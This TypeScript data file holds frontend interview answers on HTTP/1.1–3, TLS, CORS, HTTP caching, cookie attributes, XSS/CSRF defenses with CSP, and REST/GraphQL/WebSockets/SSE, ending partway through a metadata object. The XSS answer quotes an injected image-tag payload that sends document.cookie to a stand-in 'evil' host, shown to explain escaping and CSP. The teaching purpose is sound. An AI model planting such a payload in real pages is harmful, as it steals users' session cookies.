import type { Diagram } from "@/data/recursionContent";
import type { FrontendQuestionMeta, InterviewTopic } from "../types";

export const feTopicsNetwork: InterviewTopic[] = [
  {
    id: "fe-network-security",
    title: "Networking, HTTP & Security",
    icon: "🔐",
    questions: [
      {
        id: "fe-http-versions",
        question: "Compare HTTP/1.1, HTTP/2, and HTTP/3. What problem did each version solve?",
        answer: `**HTTP/1.1** is a text-based protocol that permits only one in-flight request per TCP connection, so browsers open roughly six connections per origin. **HTTP/2** switches to binary framing and multiplexes many streams over a single TCP connection, adds HPACK header compression and stream prioritization. **HTTP/3** runs HTTP semantics over QUIC (UDP) with TLS 1.3 built in, giving independent streams without TCP head-of-line blocking, faster handshakes, 0-RTT resumption, and connection migration.

## Mental model: where the bottleneck moved

- **HTTP/1.1** bottleneck: request concurrency and verbose text headers. Pipelining existed but was fragile and widely disabled.
- **HTTP/2** bottleneck: TCP head-of-line blocking. One lost packet stalls every multiplexed stream on that connection, which is terrible on lossy mobile networks.
- **HTTP/3** bottleneck: UDP throttling on some corporate networks and more complex observability/load-balancing, but it removes transport-level HoL blocking and cuts handshake round trips.

## Example walkthrough

A page loads 30 assets from one origin:

1. **HTTP/1.1:** browser queues requests across six connections; small critical CSS competes with images. Domain sharding and sprite sheets were common hacks.
2. **HTTP/2:** one connection carries all 30 streams. Headers are compressed with HPACK, and server push (now deprecated in browsers) was meant to pre-deliver assets. Resource prioritization becomes the browser's job via priority hints.
3. **HTTP/3:** the same streams run over QUIC. If one packet is lost, only the affected stream waits. On a new connection, TLS 1.3 usually completes in one round trip; resumption can send application data immediately (0-RTT).

## Comparison

| Dimension | HTTP/1.1 | HTTP/2 | HTTP/3 |
|---|---|---|---|
| Transport | TCP | TCP | QUIC over UDP |
| Multiplexing | No (per connection) | Yes | Yes, per stream |
| Head-of-line blocking | HTTP level | TCP level | Per stream only |
| Header compression | None | HPACK | QPACK |
| Encryption | Optional | De facto TLS | Mandatory TLS 1.3 |
| Handshake | TCP + TLS separate | TCP + TLS separate | Combined QUIC handshake |

## Common pitfalls

- Applying HTTP/1.1 optimization advice to HTTP/2 or HTTP/3 — concatenating everything into giant bundles or sharding domains now hurts caching and prioritization.
- Assuming HTTP/2 means "no head-of-line blocking"; packet loss on TCP still freezes all streams.
- Forgetting that HTTP/3 requires UDP 443 to be reachable; always keep HTTP/2 fallback via \`Alt-Svc\`.
- Measuring only \`nextHopProtocol\` without checking real-user latency across networks.

## Best practices

- Serve over HTTPS with HTTP/2 minimum, and enable HTTP/3 at the CDN or load balancer where supported.
- Split bundles by route and cacheability rather than to work around connection limits.
- Use \`priority\` hints or \`fetchpriority="high"\` for the LCP asset instead of relying on protocol magic.
- Verify the negotiated protocol in RUM data.

## Interview soundbite

**HTTP/1.1 solved simplicity, HTTP/2 solved concurrency over TCP, and HTTP/3 solves TCP's head-of-line blocking and handshake latency by moving to QUIC.**`,
        code: `// Measure which protocol and timing each resource actually used in the browser
const resources = performance.getEntriesByType("resource");

const summary = resources
  .filter((entry) => entry.initiatorType !== "xmlhttprequest" || entry.duration > 200)
  .map((entry) => ({
    url: new URL(entry.name).pathname,
    protocol: entry.nextHopProtocol, // "http/1.1", "h2", or "h3"
    dnsMs: Math.round(entry.domainLookupEnd - entry.domainLookupStart),
    connectMs: Math.round(entry.connectEnd - entry.connectStart),
    ttfbMs: Math.round(entry.responseStart - entry.requestStart),
    totalMs: Math.round(entry.duration),
  }));

console.table(summary);

// Compare with curl:
//   curl -sI --http2 https://example.com | head -n 1
//   curl -sI --http3 https://example.com | head -n 1
// Look for the Alt-Svc response header advertising h3 support.`,
        codeLanguage: "javascript",
        explanation: "Each HTTP version targets a different layer of the latency stack — concurrency, transport head-of-line blocking, and handshake round trips.",
        followUpQuestions: [
          "Why does HTTP/2 still suffer head-of-line blocking on a lossy mobile network?",
          "What is 0-RTT in QUIC and what replay risks does it introduce?",
          "How does header compression differ between HPACK and QPACK?",
        ],
      },
      {
        id: "fe-tls-handshake",
        question: "Walk through what happens during a TLS handshake and how HTTPS certificates are validated.",
        answer: `HTTPS is HTTP sent over TLS, which provides encryption, integrity, and server authentication. In **TLS 1.3** the handshake takes one round trip: the client sends a \`ClientHello\` with supported cipher suites, key shares, and SNI; the server replies with \`ServerHello\`, its certificate chain, and a signature proving possession of the private key; both sides derive symmetric session keys and verify a \`Finished\` message. The browser then validates the certificate chain against trusted roots and checks hostname, validity dates, and revocation.

## Mental model: identity, key exchange, then records

1. **Negotiation:** agree on TLS version, cipher suite, and ALPN protocol (for example \`h2\` or \`h3\`).
2. **Authentication:** the server proves it owns the private key matching the certificate's public key by signing the handshake transcript.
3. **Key exchange:** ephemeral Diffie-Hellman (ECDHE) creates a shared secret; forward secrecy means a stolen long-term key cannot decrypt old sessions.
4. **Certificate validation:** chain of trust from leaf to intermediate to a root in the browser's trust store, plus SAN hostname match and expiry. Revocation is checked via OCSP stapling or CRLs.
5. **Encrypted records:** all HTTP data is encrypted and integrity-protected with AEAD ciphers.

## Example walkthrough

A user visits \`https://shop.example.com\`:

- Client sends \`ClientHello\` with SNI \`shop.example.com\` and a guessed key share.
- Server (or CDN edge) returns its certificate, an intermediate certificate, a signature, and its key share.
- Browser verifies \`shop.example.com\` matches the certificate's Subject Alternative Name, the chain leads to a trusted CA, and the certificate is unexpired and not revoked.
- Both derive the same session key; browser sends \`Finished\`, then the HTTP request.
- With TLS 1.3 session resumption, a returning visitor can use a pre-shared key for a 0-RTT request, trading some replay risk for latency.

## TLS 1.2 vs TLS 1.3

| Aspect | TLS 1.2 | TLS 1.3 |
|---|---|---|
| Handshake round trips | 2-RTT typical | 1-RTT (0-RTT on resumption) |
| Cipher suites | Many, some weak | Small set of AEAD suites only |
| Key exchange | RSA or ECDHE | Ephemeral (EC)DHE or PSK |
| Forward secrecy | Optional | Mandatory |
| Renegotiation | Allowed, complex | Removed |

## Common pitfalls

- Missing intermediate certificates cause failures on some clients while desktop browsers silently fetch them.
- Mixing content (HTTPS page loading HTTP assets) triggers blocking or warnings.
- Forgetting SNI when terminating many domains on one IP, or serving an expired/wrong-host certificate.
- Assuming TLS terminates at the origin when a CDN terminates it at the edge — secure origin-to-edge traffic too.

## Best practices

- Use TLS 1.3 with automated certificate management (ACME) and HSTS (\`Strict-Transport-Security\`).
- Serve full certificate chains with OCSP stapling; monitor expiry before it happens.
- Keep an eye on handshake time in RUM; resumption and edge termination reduce it significantly.
- Use \`openssl s_client\` or SSL Labs to verify what clients actually receive.

## Interview soundbite

**TLS combines a one-round-trip authenticated key exchange with a validated certificate chain, then encrypts every HTTP record with symmetric keys.**`,
        code: `# Inspect the certificates and negotiated protocol a server actually presents
openssl s_client -connect example.com:443 -servername example.com -alpn h2 < /dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName

# Check TLS version and handshake time from curl
curl -sv --tlsv1.3 -o /dev/null https://example.com 2>&1 | grep -E "SSL connection|TLSv1.3|ALPN"

# Verify the chain and certificate transparency details
openssl s_client -connect example.com:443 -servername example.com -showcerts < /dev/null

# Force a full handshake (no resumption) to measure TTFB cost of TLS:
#   openssl s_client -connect example.com:443 -servername example.com -no_ticket`,
        codeLanguage: "bash",
        explanation: "TLS 1.3 authenticates the server via its certificate chain and finishes key exchange in one round trip, after which all HTTP traffic is symmetrically encrypted.",
        followUpQuestions: [
          "What happens if an intermediate certificate is missing from the chain?",
          "How does certificate transparency help detect mis-issued certificates?",
          "When would you use mutual TLS between a browser-facing CDN and an origin?",
        ],
      },
      {
        id: "fe-cors-preflight",
        question: "How does CORS work, when does the browser send a preflight request, and how do you fix CORS errors?",
        answer: `**CORS (Cross-Origin Resource Sharing)** is a browser-enforced relaxation of the Same-Origin Policy. A request to a different scheme, host, or port is cross-origin; the browser sends it, but blocks JavaScript from reading the response unless the server explicitly opts in with \`Access-Control-Allow-Origin\`. For "non-simple" requests the browser first sends an \`OPTIONS\` **preflight** and waits for the server to approve the method, headers, and origin before sending the real request.

## Mental model: simple vs preflighted

A request is **simple** (no preflight) only when it uses \`GET\`, \`HEAD\`, or \`POST\`, with only CORS-safelisted headers such as \`Accept\`, \`Accept-Language\`, \`Content-Language\`, or \`Content-Type\` limited to \`application/x-www-form-urlencoded\`, \`multipart/form-data\`, or \`text/plain\`. Anything else — \`PUT\`, \`DELETE\`, \`PATCH\`, custom headers like \`Authorization\` or \`X-Request-Id\`, or \`Content-Type: application/json\` — triggers a preflight.

Credentials complicate it: when the request uses \`credentials: "include"\` (cookies, HTTP auth), the server must return a specific origin (not \`*\`) and \`Access-Control-Allow-Credentials: true\`.

## Example walkthrough

A frontend at \`https://app.example.com\` calls \`https://api.example.com/orders\` with \`Authorization: Bearer ...\` and \`Content-Type: application/json\`:

1. Browser sends \`OPTIONS /orders\` with \`Origin\`, \`Access-Control-Request-Method: POST\`, and \`Access-Control-Request-Headers: authorization, content-type\`.
2. Server replies with \`Access-Control-Allow-Origin: https://app.example.com\`, \`Access-Control-Allow-Methods: POST, GET\`, \`Access-Control-Allow-Headers: authorization, content-type\`, \`Access-Control-Max-Age: 600\`.
3. Browser caches the preflight for 10 minutes and sends the real \`POST\`.
4. If the response has \`Access-Control-Allow-Origin\`, JS can read it; otherwise the browser blocks access and logs a CORS error.

## Common pitfalls and fixes

| Symptom | Real cause | Fix |
|---|---|---|
| \`No Access-Control-Allow-Origin\` | Server did not return ACAO or returned wrong origin | Configure exact frontend origin or use a same-origin proxy |
| \`credentials\` failure | Wildcard \`*\` with credentials | Echo specific origin plus \`Allow-Credentials: true\` |
| Preflight fails on \`OPTIONS\` | Auth middleware rejects \`OPTIONS\` | Let \`OPTIONS\` pass unauthenticated in middleware |
| Redirected request fails | Preflight cannot follow redirects reliably | Avoid redirects on API/preflight endpoints |
| Header not in allow-list | Missing \`Authorization\` in ACAH | Add it to \`Access-Control-Allow-Headers\` |

## Best practices

- In dev, use a Vite/Next.js proxy so the browser sees same-origin requests; keep CORS for legitimate cross-origin APIs.
- Return a small explicit allow-list of origins instead of reflecting arbitrary \`Origin\` headers.
- Set \`Access-Control-Max-Age\` to reduce preflight chatter; remember browsers cap it.
- Expose only needed response headers via \`Access-Control-Expose-Headers\`.
- Remember CORS is not authentication or server-side access control.

## Interview soundbite

**CORS is a browser-side gate: the server opts in via response headers, and non-simple requests are preflighted with OPTIONS before the real call is sent.**`,
        code: `// Express/Node middleware: allow-list origins and answer preflights
import cors from "cors";

const allowedOrigins = new Set([
  "https://app.example.com",
  "http://localhost:3000",
]);

app.use(
  "/api",
  cors({
    origin(origin, callback) {
      // Allow same-origin/tooling requests with no Origin header
      if (!origin || allowedOrigins.has(origin)) return callback(null, origin ?? false);
      return callback(new Error("Origin not allowed by CORS"));
    },
    methods: ["GET", "POST", "PUT", "DELETE", "OPTIONS"],
    allowedHeaders: ["Content-Type", "Authorization", "X-Request-Id"],
    exposedHeaders: ["X-Request-Id", "RateLimit-Remaining"],
    credentials: true,
    maxAge: 600, // cache preflight responses for 10 minutes
    optionsSuccessStatus: 204,
  })
);

// Ensure preflight requests are not blocked by auth middleware
// app.use(authMiddleware) should run AFTER cors() or skip OPTIONS.`,
        codeLanguage: "typescript",
        explanation: "CORS errors are almost always server configuration issues: the browser enforces headers, and preflights exist for non-simple requests.",
        followUpQuestions: [
          "Why does \`Content-Type: application/json\` trigger a preflight while form-encoded POST does not?",
          "What is the difference between a CORS proxy and a same-origin reverse proxy?",
          "How does CSRF relate to CORS and credentialed requests?",
        ],
      },
      {
        id: "fe-http-caching",
        question: "Explain HTTP caching: Cache-Control, ETag/Last-Modified, and CDN caching strategies.",
        answer: `HTTP caching has two mechanisms: **freshness** (\`Cache-Control\`, \`Expires\`) tells browsers and CDNs to reuse a stored response without asking the origin, while **validation** (\`ETag\`/\`If-None-Match\`, \`Last-Modified\`/\`If-Modified-Since\`) lets a client ask "has this changed?" and receive a cheap \`304 Not Modified\` if not. The right strategy is content-addressed immutable assets cached forever plus HTML/API responses that are short-lived or revalidated.

## Mental model: fresh, stale, validate

- \`Cache-Control: public, max-age=31536000, immutable\` — CDN and browser can reuse for a year; ideal for \`app.8f3a2c.js\` whose URL changes on every deploy.
- \`Cache-Control: no-cache\` — may store, but must revalidate with the origin before reuse (not "do not cache").
- \`Cache-Control: no-store\` — never store anywhere; use for sensitive or personalized data.
- \`s-maxage\` overrides \`max-age\` for shared caches (CDNs) only; \`stale-while-revalidate\` serves stale content while refreshing in the background.
- \`Vary\` tells caches which request headers change the response; missing \`Vary: Accept-Encoding\` or \`Authorization\` causes poisoned caches.
- **ETag** is an opaque validator (often a content hash); \`If-None-Match\` wins over \`If-Modified-Since\`. Weak ETags (\`W/"..."\`) allow semantically equivalent content.

## Example walkthrough

A page serves \`index.html\`, \`app.8f3a2c.js\`, and \`GET /api/me\`:

1. **HTML:** \`Cache-Control: public, max-age=0, must-revalidate\` (or \`s-maxage=60\` at CDN) plus \`ETag\`. Browser revalidates on navigation and gets \`304\` if unchanged.
2. **Hashed JS:** URL changes each build, so \`public, max-age=31536000, immutable\`. Repeat visits read from disk cache with zero network cost.
3. **API response:** \`Cache-Control: private, no-store\` or short \`max-age\` with ETag, because it contains user data.

On deploy, new HTML references new hashed filenames; old CDN entries expire naturally without purge storms.

## Strategy matrix

| Content | Cache-Control | Validator | Notes |
|---|---|---|---|
| Hashed static asset | \`public, max-age=31536000, immutable\` | optional | Never reuse a filename for new content |
| HTML document | \`public, max-age=0, s-maxage=60, stale-while-revalidate=300\` | ETag | Fast deploys via CDN |
| Public API | \`public, s-maxage=60, stale-while-revalidate=120\` | ETag | Vary on relevant headers |
| User-specific API | \`private, no-store\` | — | Avoid accidental shared caching |

## Common pitfalls

- Using \`no-cache\` when you mean \`no-store\`, or vice versa.
- Caching \`index.html\` aggressively so users keep loading old asset URLs after deploy.
- Forgetting \`Vary: Accept-Encoding\` (or serving uncompressed variants to caches).
- Fragmenting the CDN cache with tracking query parameters unless \`Vary\`/\`Cache-Key\` normalization is configured.
- Relying on \`Last-Modified\` alone; it has one-second granularity and can miss rapid changes.

## Best practices

- Content-hash filenames and cache them immutably; keep HTML short-lived.
- Use CDN cache keys deliberately and purge by tag or surrogate key.
- Prefer ETags for APIs; support conditional requests on the server.
- Test with \`curl -I\` and browser DevTools "Disable cache" off/on to verify real behavior.

## Interview soundbite

**Freshness avoids requests, validation shrinks requests, and the URL-hash-plus-immutable-cache pattern makes deploys instant and cache hits free.**`,
        code: `# Hashed static asset: cache forever in browsers and CDNs
HTTP/1.1 200 OK
Content-Type: application/javascript
Cache-Control: public, max-age=31536000, immutable
ETag: "8f3a2c9d"

# HTML shell: always revalidate at the edge, serve stale while refreshing
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0, s-maxage=60, stale-while-revalidate=300
ETag: "index-v42"

# Conditional revalidation returns a tiny 304 with no body
GET /index.html HTTP/1.1
If-None-Match: "index-v42"
---
HTTP/1.1 304 Not Modified
ETag: "index-v42"
Cache-Control: public, max-age=0, s-maxage=60, stale-while-revalidate=300

# Private API data: never store in shared or browser caches
HTTP/1.1 200 OK
Cache-Control: private, no-store
Vary: Authorization, Accept-Encoding`,
        codeLanguage: "http",
        explanation: "Use immutable long-lived caching for content-hashed assets and ETag-based revalidation or short shared lifetimes for HTML and API responses.",
        followUpQuestions: [
          "What is the performance difference between hitting browser cache and revalidating with a 304?",
          "How would you invalidate a widely cached asset within seconds of a deploy?",
          "What does stale-while-revalidate change about perceived latency?",
        ],
      },
      {
        id: "fe-cookies-samesite",
        question: "How do cookies work with Secure, HttpOnly, SameSite, and Domain/Path? How do they affect auth and CSRF?",
        answer: `Cookies are small key-value strings the server sets with \`Set-Cookie\` and the browser attaches to matching requests. Security and scope are controlled by attributes: \`Secure\` sends the cookie only over HTTPS, \`HttpOnly\` hides it from JavaScript, \`SameSite\` controls cross-site sending, \`Domain\`/\`Path\` define which requests receive it, and \`Max-Age\`/\`Expires\` define lifetime. For session authentication, use \`HttpOnly; Secure; SameSite=Lax\` or \`Strict\` with \`Path=/\` — and pair state-changing requests with CSRF protection.

## Mental model: scope, confidentiality, cross-site behavior

- **Scope:** without \`Domain\`, the cookie is host-only (sent only to the exact host that set it). Setting \`Domain=.example.com\` shares it with subdomains — usually avoid broadening it. \`Path\` is a prefix match, not a security boundary.
- **Transport:** \`Secure\` prevents plaintext leakage; modern browsers also treat \`__Host-\` prefixed cookies as requiring \`Secure\`, \`Path=/\`, and no \`Domain\`, locking them to the exact host.
- **Script access:** \`HttpOnly\` blocks \`document.cookie\`, mitigating token theft via XSS, though XSS can still perform actions as the user.
- **Cross-site sending:** \`SameSite=Lax\` (default in modern browsers) sends cookies on top-level GET navigations but not on cross-site POST/fetch/XHR. \`SameSite=Strict\` never sends cross-site. \`SameSite=None\` requires \`Secure\` and is needed for legitimate third-party embeds or cross-site APIs using cookies.

## Example walkthrough

A user logs in at \`https://app.example.com\`:

1. \`POST /login\` returns \`Set-Cookie: __Host-session=abc123; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600\`.
2. Subsequent same-site fetches to \`/api\` include the cookie automatically; JS cannot read it.
3. A malicious page at \`evil.com\` submits a hidden cross-site form POST to \`https://app.example.com/transfer\`: with \`SameSite=Lax\`, modern browsers withhold the cookie, blocking the classic CSRF attack. Top-level link navigations still work, preserving normal UX.
4. If the app needs embedded cross-site calls with cookies, it must use \`SameSite=None; Secure\` and add CSRF tokens or Origin checks.

## Trade-offs

| Attribute | Benefit | Trade-off / caveat |
|---|---|---|
| \`HttpOnly\` | XSS cannot exfiltrate cookie | JS cannot attach it to cross-origin APIs directly |
| \`Secure\` | HTTPS-only transport | Cookie absent on accidental HTTP |
| \`SameSite=Strict\` | Strongest CSRF defense | Breaks navigating in from external links |
| \`SameSite=Lax\` | Good default balance | Cross-site POST/XHR loses cookie |
| \`SameSite=None\` | Third-party cookie flows | Needs \`Secure\`; blocked by privacy settings/tracking prevention |
| \`Domain=.example.com\` | Subdomain sharing | Any subdomain can overwrite or read host-wide cookies |

## Common pitfalls

- Relying on \`SameSite=Lax\` alone for CSRF protection on top-level GET actions that mutate state; use POST/PUT/DELETE plus CSRF tokens.
- Storing JWTs in \`localStorage\` to avoid cookie issues, which exposes them to any XSS; prefer \`HttpOnly\` cookies with CSRF defenses.
- Setting a \`Domain\` attribute too broadly, or accidentally creating duplicate cookies with the same name on host and parent domain.
- Assuming third-party cookies still work; Safari/Firefox and Chrome's privacy changes block or partition them.

## Best practices

- Use \`__Host-\` prefix, \`Secure\`, \`HttpOnly\`, \`SameSite=Lax\`, and \`Path=/\` for session cookies.
- Regenerate session IDs on login and rotate on privilege changes; set explicit \`Max-Age\`.
- Validate \`Origin\`/\`Referer\` and use per-session CSRF tokens or double-submit patterns for state-changing endpoints.
- Keep auth cookies minimal; store session state server-side or use short-lived tokens with refresh rotation.

## Interview soundbite

**Cookies are automatically attached credentials, so treat every cookie as a scope, confidentiality, and CSRF decision — \`__Host-\`, \`HttpOnly\`, \`Secure\`, and \`SameSite\` are your defaults.**`,
        code: `// Setting a hardened session cookie in an Express-style handler
import type { Response } from "express";
import crypto from "node:crypto";

export function issueSession(res: Response, userId: string, sessionStore: Map<string, string>) {
  const sessionId = crypto.randomBytes(32).toString("base64url");
  sessionStore.set(sessionId, userId);

  res.cookie("__Host-session", sessionId, {
    path: "/",          // __Host- requires Path=/
    secure: true,       // HTTPS only
    httpOnly: true,     // not readable from document.cookie
    sameSite: "lax",    // sent on top-level navigation, blocked cross-site POST
    maxAge: 60 * 60 * 1000,
  });

  // For stronger CSRF protection, also set a readable token cookie
  // and require the client to echo it in an X-CSRF-Token header.
  const csrfToken = crypto.randomBytes(24).toString("base64url");
  res.cookie("csrf_token", csrfToken, {
    path: "/",
    secure: true,
    httpOnly: false,
    sameSite: "lax",
    maxAge: 60 * 60 * 1000,
  });
}`,
        codeLanguage: "typescript",
        explanation: "Cookie attributes separate scope, transport security, script access, and cross-site behavior, and those choices directly shape your auth and CSRF design.",
        followUpQuestions: [
          "Why does SameSite=Lax not fully prevent CSRF on GET endpoints that change state?",
          "What breaks when you set SameSite=Strict on a session cookie?",
          "Compare storing session tokens in HttpOnly cookies versus memory and localStorage.",
        ],
      },
      {
        id: "fe-xss-csrf-csp",
        question: "How do XSS and CSRF differ, and how do CSP and security headers mitigate them?",
        answer: `**XSS** injects and executes attacker-controlled script in your origin, letting the attacker act as the user and read page data; **CSRF** does not inject code at all — it tricks the victim's browser into sending an authenticated request to your site from another origin. Defenses differ: XSS requires output encoding, sanitization, Trusted Types, and a strict **Content-Security-Policy**; CSRF requires **SameSite** cookies, CSRF tokens, and \`Origin\` checks. Security headers harden both.

## Mental model: different trust failures

- **XSS is a script-injection bug.** It comes from rendering untrusted data as HTML, \`dangerouslySetInnerHTML\`, unsafe \`eval\`, or attacker-controlled URLs like \`javascript:\`. Stored XSS persists in your database; reflected XSS rides a crafted link; DOM XSS happens entirely client-side via sinks like \`innerHTML\`.
- **CSRF is a confused-deputy bug.** The browser automatically attaches cookies to cross-site requests, so \`evil.com\` can make the victim's browser submit a form or fetch to your API. It exploits ambient authority, not code execution.
- **CSP** is a defense-in-depth allow-list of where scripts, styles, images, and connections may come from; with nonces or hashes it blocks inline and injected scripts.

## Example walkthrough

A comment app renders user text.

1. **XSS attempt:** a comment contains \`<img src=x onerror=fetch('//evil/?c='+document.cookie)>\`. Rendering via \`textContent\` or React's JSX escaping shows literal text; if the app used \`innerHTML\`, script executes. A CSP of \`script-src 'self' 'nonce-abc'\` blocks the inline event handler. An \`HttpOnly\` cookie also hides the session from \`document.cookie\`.
2. **CSRF attempt:** on \`evil.com\`, a hidden form auto-submits \`POST https://bank.example/transfer\` with the user's session cookie. \`SameSite=Lax/Strict\` prevents the cookie from riding along on cross-site POST, and requiring a CSRF token or checking \`Origin\` rejects the request even if cookies are sent.

## Defenses mapped

| Threat | Primary controls | Defense in depth |
|---|---|---|
| XSS | Context-aware output encoding, sanitize HTML (DOMPurify), avoid \`innerHTML\` | CSP with nonces/hashes, Trusted Types, \`HttpOnly\` cookies |
| CSRF | \`SameSite=Lax/Strict\`, CSRF tokens, \`Origin\`/\`Referer\` validation | Avoid state-changing GETs, re-auth for sensitive actions |
| Clickjacking | \`Content-Security-Policy: frame-ancestors 'none'\` | \`X-Frame-Options: DENY\` (legacy) |
| Transport downgrade | \`Strict-Transport-Security\` | HSTS preload |
| MIME sniffing | \`X-Content-Type-Options: nosniff\` | Correct \`Content-Type\` |
| Data leakage | \`Referrer-Policy: strict-origin-when-cross-origin\` | \`Permissions-Policy\` to disable unused APIs |

## Common pitfalls

- A CSP with \`'unsafe-inline'\` or broad \`https:\` sources provides little XSS protection; nonces or hashes are required for robust script control.
- Sanitizing on input instead of output, or trying to strip HTML with regex instead of a maintained sanitizer.
- Believing CORS blocks CSRF: simple cross-site form POSTs are sent regardless; CORS only prevents reading the response.
- Storing JWTs in \`localStorage\` and assuming CSRF tokens alone solve XSS token theft.
- Forgetting \`base-uri\` and \`object-src\` in CSP, which attackers can abuse for script injection.

## Best practices

- Encode by context (HTML, attribute, URL, JS) and sanitize rich text with a library like DOMPurify on a strict allow-list.
- Roll out CSP in report-only mode, then enforce with per-request nonces and \`strict-dynamic\`.
- Send a baseline header set from middleware and monitor violations via \`report-to\`.
- Use framework helpers: React escapes by default; Angular sanitizes; still audit escape hatches.

## Interview soundbite

**XSS is untrusted data executing as code in your origin; CSRF is the browser attaching your user's credentials to someone else's request — encode and constrain scripts for XSS, and control cookie attachment plus request origin for CSRF.**`,
        code: `// Baseline security headers for a Next.js / Express style app
const securityHeaders = {
  "Content-Security-Policy": [
    "default-src 'self'",
    "script-src 'self' 'nonce-{NONCE}' 'strict-dynamic'",
    "style-src 'self' 'unsafe-inline'",
    "img-src 'self' data: https://cdn.example.com",
    "connect-src 'self' https://api.example.com",
    "frame-ancestors 'none'",
    "base-uri 'self'",
    "object-src 'none'",
    "report-to csp-endpoint",
  ].join("; "),
  "Strict-Transport-Security": "max-age=63072000; includeSubDomains; preload",
  "X-Content-Type-Options": "nosniff",
  "Referrer-Policy": "strict-origin-when-cross-origin",
  "Permissions-Policy": "camera=(), microphone=(), geolocation=()",
};

// Next.js: apply to every response
export function middleware(_request: Request) {
  const nonce = crypto.randomUUID().replace(/-/g, "");
  const headers = new Headers();
  for (const [key, value] of Object.entries(securityHeaders)) {
    headers.set(key, value.replace("{NONCE}", nonce));
  }
  return new Response(null, { headers });
}`,
        codeLanguage: "typescript",
        explanation: "XSS and CSRF exploit different mechanisms — script injection versus ambient credentials — so their defenses are complementary, not interchangeable.",
        followUpQuestions: [
          "How does a nonce-based CSP block XSS even if an attacker injects a script tag?",
          "Why is SameSite=Lax not sufficient CSRF protection for every application?",
          "How would you sanitize user-generated HTML safely on both server and client?",
        ],
      },
      {
        id: "fe-rest-graphql-websockets-sse",
        question: "Compare REST, GraphQL, WebSockets, and Server-Sent Events. When would you choose each?",
        answer: `Use **REST** for resource-oriented CRUD with strong HTTP caching; use **GraphQL** when clients need flexible, nested data shapes from many resources and you want a typed schema; use **WebSockets** for low-latency, bidirectional, full-duplex messaging; and use **Server-Sent Events (SSE)** for one-way server-to-client streams like notifications or token streaming over plain HTTP. They are not mutually exclusive — many apps combine REST for commands, SSE for updates, and WebSockets only where interactivity is genuinely bidirectional.

## Mental model: request shape and direction

- **REST:** stateless HTTP verbs on URLs (\`GET /orders/42\`). Caching, status codes, and CDNs come for free. Over-fetching and multiple round trips appear with deeply related UI data.
- **GraphQL:** one endpoint, client-specified queries, typed schema and introspection. Resolves over-fetching and under-fetching but loses easy HTTP caching and adds query-cost/complexity concerns (N+1 resolvers, persisted queries).
- **WebSockets:** a single TCP connection upgraded from HTTP with \`Upgrade: websocket\`, then framed messages in both directions. Ideal for chat, multiplayer cursors, trading ticks; you own reconnection, heartbeats, and scaling stateful connections.
- **SSE:** one HTTP response with \`Content-Type: text/event-stream\` carrying \`data:\` lines. Auto-reconnects with \`Last-Event-ID\`, works through proxies, and is trivial to consume — but it is server-to-client only, and HTTP/1.1 limits connections per origin (HTTP/2 removes this).

## Example walkthrough

A dashboard needs initial data, live prices, and order submission:

- \`GET /api/portfolio\` (REST) fetches cached, cacheable snapshot data with ETags.
- \`GET /api/prices/stream\` (SSE) pushes price ticks one way; the browser's \`EventSource\` reconnects automatically and resumes via \`Last-Event-ID\`.
- \`POST /api/orders\` (REST) submits an order with idempotency key. If the app also needs sub-100ms order-book manipulation shared across clients, a WebSocket channel handles bidirectional frames.
- GraphQL could aggregate portfolio + instruments in one typed query, but you would add persisted queries and caching to keep latency predictable.

## Comparison

| Concern | REST | GraphQL | WebSockets | SSE |
|---|---|---|---|---|
| Direction | Request/response | Request/response | Bidirectional | Server → client |
| Transport | HTTP | HTTP | TCP via HTTP upgrade | HTTP |
| Caching | Native HTTP/CDN | Hard, needs config | N/A | Limited |
| Best fit | CRUD, public APIs | Aggregating many resources | Chat, collaboration, games | Notifications, token streams |
| Complexity | Low | Medium–high | High (stateful infra) | Low |

## Common pitfalls

- Using WebSockets for simple notifications, paying for stateful scaling and reconnection logic that SSE gives free.
- Sending REST mutations via GET, breaking caching and CSRF safety.
- Treating GraphQL as a magic performance fix while introducing N+1 resolver queries and unbounded query depth.
- Ignoring proxy timeouts and heartbeats on long-lived connections; idle connections get severed.

## Best practices

- Prefer REST or tRPC for internal CRUD and SSE for one-way updates; add WebSockets only for true bidirectionality.
- Put versioning, pagination, and consistent error envelopes in your REST design.
- For GraphQL, use persisted queries, depth/complexity limits, DataLoader batching, and GET caching for queries.
- Handle WebSocket auth at connection time, validate every inbound message, and implement exponential-backoff reconnect with heartbeats.

## Interview soundbite

**Choose the protocol by traffic direction and caching needs: REST for resources, GraphQL for flexible aggregation, SSE for server push, and WebSockets for real-time bidirectional interaction.**`,
        code: `// SSE stream with automatic reconnect and a WebSocket for bidirectional chat
const events = new EventSource("/api/prices/stream", { withCredentials: true });

events.onmessage = (event) => {
  const tick = JSON.parse(event.data);
  updateTicker(tick.symbol, tick.price);
};

events.onerror = () => {
  // EventSource retries automatically; close only after repeated failures
  console.warn("SSE connection interrupted, browser will reconnect");
};

function connectChat(roomId, onMessage) {
  const protocol = location.protocol === "https:" ? "wss" : "ws";
  const socket = new WebSocket(
    protocol + "://" + location.host + "/ws/rooms/" + roomId
  );

  socket.addEventListener("open", () => {
    socket.send(JSON.stringify({ type: "join", roomId }));
  });

  socket.addEventListener("message", (event) => {
    const payload = JSON.parse(event.data);
    if (payload.type === "message") onMessage(payload);
  });

  socket.addEventListener("close", () => {
    // Reconnect with exponential backoff and jitter
    setTimeout(() => connectChat(roomId, onMessage), 1000 + Math.random() * 2000);
  });
}`,
        codeLanguage: "javascript",
        explanation: "Protocol choice follows from data direction, caching requirements, and how much stateful infrastructure you are willing to operate.",
        followUpQuestions: [
          "How do you scale WebSockets horizontally across multiple servers?",
          "Why is HTTP caching difficult with GraphQL, and how can persisted queries help?",
          "When does SSE become impractical, and how do HTTP/2 connection limits affect it?",
        ],
      },
    ],
  },
];

export const feMetaNetwork: Record<string, FrontendQuestionMeta> = {
  "fe-http-versions": {
    slug: "http-1-1-vs-http-2-vs-http-3",
    difficulty: "medium",
    priority: "very-high",
    tags: ["http", "http2", "http3", "quic", "networking"],
    relatedQuestionIds: ["fe-tls-handshake", "fe-http-caching", "fe-resource-hints-caching"],
    estimatedReadMinutes: 6,
    frontendVersions: ["HTTP/2", "HTTP/3", "QUIC"],
  },
  "fe-tls-handshake": {
    slug: "tls-handshake-and-certificates",
    difficulty: "hard",
    priority: "very-high",
    tags: ["https", "tls", "certificates", "security", "networking"],
